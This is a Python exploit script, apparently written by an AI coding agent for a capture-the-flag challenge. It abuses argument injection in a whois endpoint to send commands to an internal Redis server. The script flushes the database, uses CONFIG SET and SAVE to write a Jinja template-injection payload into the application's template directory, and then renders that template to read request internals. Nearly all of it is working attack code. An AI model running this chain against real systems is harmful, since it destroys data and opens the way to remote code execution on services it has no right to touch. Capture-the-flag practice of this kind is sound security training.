#!/usr/bin/env python3
import os
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BASE = os.environ.get("CHAL_BASE", "http://e8fe605d01e94475a3eb418ecd20d9420.chal2.teagod.tech:8003").rstrip("/")
OUT = Path(__file__).resolve().parent / "request_context"
OUT.mkdir(exist_ok=True)

def api(domain):
    req = urllib.request.Request(
        BASE + "/api/whois",
        data=urllib.parse.urlencode({"domain": domain}).encode(),
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-request-context"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

def redis(cmd):
    return api(f"-h 127.0.0.1 -p 6379 {cmd}")

def render(name, params):
    q = {"tpl": name}
    q.update(params)
    try:
        with urllib.request.urlopen(BASE + "/render?" + urllib.parse.urlencode(q), timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

name = "reqctx"
payload = "{{request|attr(request.args.a)}}"
lines = []
for cmd in [
    "FLUSHDB",
    "CONFIG SET dir /app/tpl",
    f"CONFIG SET dbfilename {name}.tpl",
    f"SET {name} {payload}",
    "SAVE",
]:
    st, out = redis(cmd)
    lines.append(f"{cmd} => {st} {out[:500]}")

for params in [
    {"a": "__class__"},
    {"a": "method"},
    {"a": "path"},
    {"a": "args"},
]:
    st, body = render(name, params)
    lines.append(f"render {params} => {st}\n{body[:2000]}")

(OUT / "summary.txt").write_text("\n".join(lines), errors="replace")
print((OUT / "summary.txt").read_text())
